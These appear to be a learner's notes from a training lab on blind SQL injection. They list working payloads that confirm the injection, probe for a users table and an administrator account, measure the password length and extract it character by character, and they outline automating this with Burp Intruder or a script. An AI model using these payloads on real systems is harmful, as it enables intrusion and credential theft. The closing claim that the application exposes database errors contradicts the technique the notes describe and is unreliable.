* Vulnerability: Blind SQLi with Conditional Response
* Payload: TrackingId=xyz' AND '1'='1   → Welcome back appears (true)
	   TrackingId=xyz' AND '1'='2   → Welcome back disappears (false)
	   ' AND (SELECT 'a' FROM users LIMIT 1)='a          → confirms users table exists
           ' AND (SELECT 'a' FROM users WHERE username='administrator')='a   → confirms user exists
	   ' AND (SELECT 'a' FROM users WHERE username='administrator' AND LENGTH(password)>1)='a
	   ' AND (SELECT SUBSTRING(password,1,1) FROM users WHERE username='administrator')='a

* What i did: 
-- Step 1: Confirm Blind SQLi exists using the payloads 
  TrackingId=xyz' AND '1'='1   → Welcome back appears (true)
  TrackingId=xyz' AND '1'='2   → Welcome back disappears (false)
  if behaviour differs, I have a boolean signal channel
-- Step 2: Confirm target table and user exist
   ' AND (SELECT 'a' FROM users LIMIT 1)='a          → confirms users table exists
   ' AND (SELECT 'a' FROM users WHERE username='administrator')='a   → confirms user exists   
-- Step 3: Find password length
   ' AND (SELECT 'a' FROM users WHERE username='administrator' AND LENGTH(password)>1)='a
-- Step 4: Extract each character
   ' AND (SELECT SUBSTRING(password,1,1) FROM users WHERE username='administrator')='a
   Change position (1,2,3...) and character (a-z,0-9) until Welcome back appears. That character is correct.
-- Step 5: Automation:
   Manual extraction is too slow. So i use Burpe Intruder(one position at a time, Simple list a-z+0-9, grep for "Welcome back") or write a Python requests script to automate all 720 combinations.
-- Step 6: Binary search optimization:
   Instead of testing equality for each character, use > comparisons to narrow down the value faster. Test >'m' if true, character is in second half of alphabet. Halves the number of requests needed.

* Key concept:
-- The application exposes database errors to the user. If attacker-controlled input can influence those errors, the errors may disclose database structure
   I extracted a 20-character password from  a database that showed me absolutely nothing, using only one bit of information per request. That the power and patience of blind SQLi.
